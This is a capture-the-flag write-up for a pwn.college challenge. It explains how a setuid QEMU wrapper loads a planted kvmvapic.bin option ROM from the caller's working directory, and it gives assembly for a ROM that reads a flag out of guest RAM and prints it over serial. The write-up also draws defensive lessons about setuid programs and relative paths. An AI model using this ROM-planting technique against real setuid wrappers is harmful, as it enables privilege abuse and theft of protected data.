+++
title = "An Elf's Current Workbench"
date = '2026-12-02T12:00:00Z'
author = 's4ch'
description = "Advent of Pwn 2026 day 2: An Elf's Current Workbench, a pwn.college writeup."
summary = "The flag is in guest RAM at 1 MiB and you control nothing, except the option ROM QEMU loads before the floppy, which it finds by relative path."
slug = 'day-02-an-elfs-current-workbench'
draft = false

categories = ['writeups']
series = ['Advent of Pwn 2026']
tags = ['ctf', 'pwn.college', 'advent-of-pwn', 'writeup', 'qemu', 'option-rom', 'bios', 'setuid', 'real-mode']

day = 2
status = 'Solved'
difficulty = 'Medium'
platform = 'pwn.college'
challenge_class = 'qemu / option ROM / setuid'

ShowReadingTime = true
ShowWordCount = true
showtoc = true
tocopen = true
+++

> *"before the floppy even clicked, the machine tried to access some strange instructions no elf
> remembered leaving on the workbench. Wait—has it really always done that?"*

---

## The short version

You get a QEMU machine that boots a 512-byte floppy and draws a twinkling Christmas tree over
serial. The floppy is root-owned and read-only. The QEMU command line is baked into a setuid
script you can't edit. There is nothing to type at. The bootloader never reads serial input.

So at first glance you control absolutely nothing.

Except the flag is sitting in guest RAM at 1 MiB, and before the floppy ever runs, QEMU loads an
option ROM called `kvmvapic.bin` and the BIOS executes it. QEMU finds that file by *relative
path first*. So you drop your own `kvmvapic.bin` in whatever directory you launch from, and the
machine runs your code before it runs Santa's.

Mine enables A20, reads 0xFFFF:0x0010, and spits it at the serial port.

**Root cause:** `qemu_find_file()` tries the bare filename against the current working directory
before it searches the system firmware paths, so an unprivileged caller picks the option ROM that
a setuid QEMU executes.

---

## What you actually get: a setuid QEMU with a frozen command line

`/challenge/boot` is setuid root, and it's four lines:

```sh
#!/usr/bin/exec-suid -- /bin/bash -p
exec /usr/bin/qemu-system-x86_64 \
    -machine pc,accel=kvm:tcg -smp 1 -m 128M \
    -no-user-config -nodefaults -display none -monitor none -nic none \
    -serial stdio -no-reboot \
    -drive file=/challenge/boot.img,if=floppy,format=raw,readonly=on \
    -device loader,file=/flag,addr=0x100000,force-raw=on
```

Read the last line twice. `-device loader,file=/flag,addr=0x100000` tells QEMU to **copy the flag
file straight into guest physical memory at 1 MiB** before the CPU starts. Not a disk, not a
device, just bytes in RAM, placed there by a root process.

So the flag is in the machine from the very first instruction. The whole challenge is getting the
machine to read address `0x100000` and say it out loud.

And look at what's locked down. No `"$@"`, so you can't add arguments. `-monitor none`, so no
monitor. `-nic none`, no network. `-no-user-config`, so `/etc/qemu` and `~/.config/qemu` are out,
which is itself a tell that config files were on the author's mind. The floppy is `readonly=on`
and root-owned 644:

```
-rwsr-xr-x 1 root root  350 Dec  1 23:40 boot
-rw-r--r-- 1 root root  512 Dec  2 23:52 boot.img
```

I spent a while trying to find a way in through the bootloader itself before accepting there
wasn't one.

---

## The floppy is a dead end (but read it anyway)

512 bytes, and it's a neat little program. It sets up serial through `int 0x14`, seeds a PRNG
from the RTC, draws a tree, then loops forever twinkling four lights:

```
   a:	31 d2                	xor    dx,dx
   c:	b8 e3 00             	mov    ax,0xe3
   f:	cd 14                	int    0x14
  11:	b8 c0 07             	mov    ax,0x7c0
  14:	8e d8                	mov    ds,ax
  16:	30 e4                	xor    ah,ah
  18:	cd 1a                	int    0x1a
  1a:	31 ca                	xor    dx,cx
  1c:	83 ca 01             	or     dx,0x1
  1f:	89 16 c6 01          	mov    WORD PTR ds:0x1c6,dx
```

`int 0x1a` with `ah=0` returns the RTC tick count, it gets folded into a seed at `ds:0x1c6`, and
an xorshift at `0xc7` drives which light changes next. That's the "at some benches the tree never
lights up" flavour: the pattern depends on when you booted.

I went looking for a bug in it, because "seeded from the clock" smells like something you can
control by choosing your boot time. There isn't one. I checked every index:

- `di` walks `0x1c8..0x1cb` and the loop bound at `0x81` is `cmp di,0x1cc`. Four lights, in range.
- The colour lookup is `xlat` off `bx=0x1c2` with `al` forced into `0..3` by `and al,0x3; inc al`
  then `dec al`. Four-byte table at `0x1c2`. In range.
- The string table read `mov si,[bx+0x196]` has `bx = (di-0x1c8)*2`, so `0,2,4,6`. Four entries.
  In range.
- Every `call`/`ret` is balanced, and the stack at `0x7c00` grows away from the sector.

No overflow, no stray jump. The bootloader is clean. Which was mildly annoying, because the hint
clearly says the machine runs instructions nobody put there. I was just looking in the wrong
place.

---

## Looking before the floppy, at what the BIOS runs first

The hint says *before the floppy even clicked*. So stop reading the floppy and go see what runs
before it. I ran my own QEMU with the same arguments and `-d in_asm`, then pulled out every
distinct address that actually executed:

```sh
qemu-system-x86_64 ... -d in_asm -D /tmp/trace.log
```

Most of it is the boot sector at `0x7c00` and SeaBIOS up in `0x6ff…`, but there's this:

```
0x000c0003:  06                       pushw    %es
0x000c0004:  0e                       pushw    %cs
0x000c0005:  07                       popw     %es
0x000c0006:  31 c0                    xorw     %ax, %ax
0x000c0008:  b9 00 10                 movw     $0x1000, %cx
0x000c000b:  8d 3e 00 03              leaw     0x300, %di
0x000c000f:  fc                       cld      
0x000c0010:  f3 ab                    rep stosw %ax, %es:(%di)
0x000c0012:  07                       popw     %es
0x000c0013:  b8 20 00                 movw     $0x20, %ax
0x000c0016:  e7 7e                    outw     %ax, $0x7e
0x000c0018:  cb                       lretw    
```

`0xc0000` is the option ROM window. Something is there, the BIOS is far-calling it, and it runs
*before* the floppy. That's the "strange instructions no elf remembered leaving on the
workbench", and the answer to "has it really always done that?" is yes: every `-machine pc`
guest does.

Ask QEMU what it is:

```
(qemu) info roms
fw=genroms/kvmvapic.bin size=0x002400 name="kvmvapic.bin"
addr=<16 hex> size=0x040000 mem=rom name="bios-256k.bin"
...
addr=<16 hex> size=0x000039 mem=ram name="/tmp/fakeflag"
```

Two things in one output. `kvmvapic.bin` is the mystery ROM. QEMU adds it automatically for the
`pc` machine, nothing on the command line asked for it. And the flag really is sitting at
`0x100000` as plain RAM, and it's **still there after boot**. I dumped it with `xp /72c 0x100000`
and read it back.

---

## Hijacking the ROM: qemu_find_file() tries the bare path first

So: can I choose that file?

`/usr/share/qemu/kvmvapic.bin` is root-owned in a root-owned directory, so not by overwriting it.
But QEMU's `qemu_find_file()` tries the name as a plain path before it searches the firmware
directories, and a plain path is resolved against the **current working directory**, which a
setuid binary happily inherits from whoever launched it.

My first attempt was wrong. I read `fw=genroms/kvmvapic.bin` and made a `genroms/` directory:

```
$ mkdir -p genroms && cp rom.bin genroms/kvmvapic.bin
(qemu) info roms
fw=genroms/kvmvapic.bin size=0x002400 name="kvmvapic.bin"
```

Still `0x2400`, 9216 bytes, the system file, not my 2048-byte one. The `fw=` string is the
**fw_cfg path**, not the filename being looked up. `rom_add_vga("kvmvapic.bin")` puts the file in
the `genroms` fw_cfg directory, but the name handed to the file lookup is just `kvmvapic.bin`,
no directory at all.

Drop it in the cwd directly instead:

```
$ cp rom.bin kvmvapic.bin
(qemu) info roms
fw=genroms/kvmvapic.bin size=0x000800 name="kvmvapic.bin"
```

`0x800`. That's mine. QEMU loaded my file out of the directory I happened to be standing in, and
the BIOS is going to execute it.

---

## The ROM: 0x55 0xAA, size in blocks, entry at offset 3, checksum zero

An option ROM needs a `0x55 0xAA` signature, its size in 512-byte blocks at offset 2, an entry
point at offset 3 that the BIOS far-calls, and all its bytes summing to zero mod 256.

The only real subtlety is **A20**. At boot the A20 gate is off, so address line 20 is forced low
and `0xFFFF:0x0010`, which should be linear `0x100000`, wraps around to `0x000000` and you read
the interrupt vector table instead of the flag. One `out` to port 0x92 fixes it:

```asm
    db 0x55, 0xAA          ; option ROM signature
    db 4                   ; length in 512-byte blocks
    jmp short start        ; BIOS far-calls offset 3
    nop

start:
    pusha
    push ds
    push es

    in  al, 0x92           ; fast A20 gate, or 0xFFFF:0x0010 wraps to 0
    or  al, 2
    out 0x92, al

    mov ax, 0xFFFF
    mov es, ax
    mov si, 0x0010         ; es:si -> 0xFFFF0 + 0x10 = 0x100000
    mov cx, 80
```

Then just walk it out to COM1, polling the line-status register so nothing gets dropped:

```asm
putc:
    push ax
    push dx
    mov ah, al
    mov dx, 0x3FD
.wait:
    in  al, dx
    test al, 0x20
    jz  .wait
    mov dx, 0x3F8
    mov al, ah
    out dx, al
    pop dx
    pop ax
    ret
```

I went to the UART directly rather than `int 0x14` because I didn't want to depend on how far
along the BIOS was when my ROM gets called. It also `retf`s cleanly at the end, so the tree still
boots afterwards, which is a nice touch when you want to prove you didn't just break the machine.

Build it, fix the header, stand in the right directory, go:

```
$ cd ~/w2 && ls
kvmvapic.bin
$ /challenge/boot
pwn.college{...}

      *
     /_\
    /   \
   /_____\
      |
Merry Christmas!
```

Flag first, then the tree lights up as normal.

---

## Root cause: the bug was in the plumbing, not the thing I was pointed at

The bug isn't in the thing you're pointed at. The floppy is a complete, correct little program
and I burned real time proving it. Everything interesting happens in the plumbing that nobody
wrote down: a ROM QEMU adds on its own, loaded by a path lookup that prefers your working
directory.

Two patterns worth keeping:

**Setuid plus relative paths is the whole bug.** `/challenge/boot` is careful about its
arguments: no `"$@"`, `-no-user-config`, monitor and network off. But it never changes directory,
and QEMU resolves a firmware name against the cwd before the system paths. Every hardening
decision on that command line is undone by one inherited environment value. If you're writing a
setuid wrapper, the cwd is attacker-controlled input just like `argv` and the environment.

**Read what the emulator adds for you, not just what you asked for.** `-nodefaults` and
`-nic none` make it feel like a bare machine. It isn't: `info roms` lists firmware you never
requested, and any of it that gets executed is attack surface. Tracing with `-d in_asm` and
diffing executed addresses against "where do I think code lives" found it in about a minute,
after I'd spent much longer staring at a 512-byte boot sector that was fine.

And the hint was accurate, which is the fun part: *"before the floppy even clicked, the machine
tried to access some strange instructions no elf remembered leaving on the workbench"* is a
precise description of the option ROM scan. *"Has it really always done that?"* Yes. It always
has.

---

## Files

| path | what |
|---|---|
| `rom.asm` | the option ROM: A20 on, read 0xFFFF:0x0010, dump to COM1, return |
| `build.sh` | assembles it and fixes the size byte and checksum |
| `src/boot.sh` | `/challenge/boot`, the setuid QEMU wrapper |
| `src/boot.img` | the 512-byte Christmas-tree bootloader (a dead end, but a tidy one) |

To reproduce: `./build.sh`, then `cd` into a directory containing the resulting `kvmvapic.bin`
and run `/challenge/boot`.
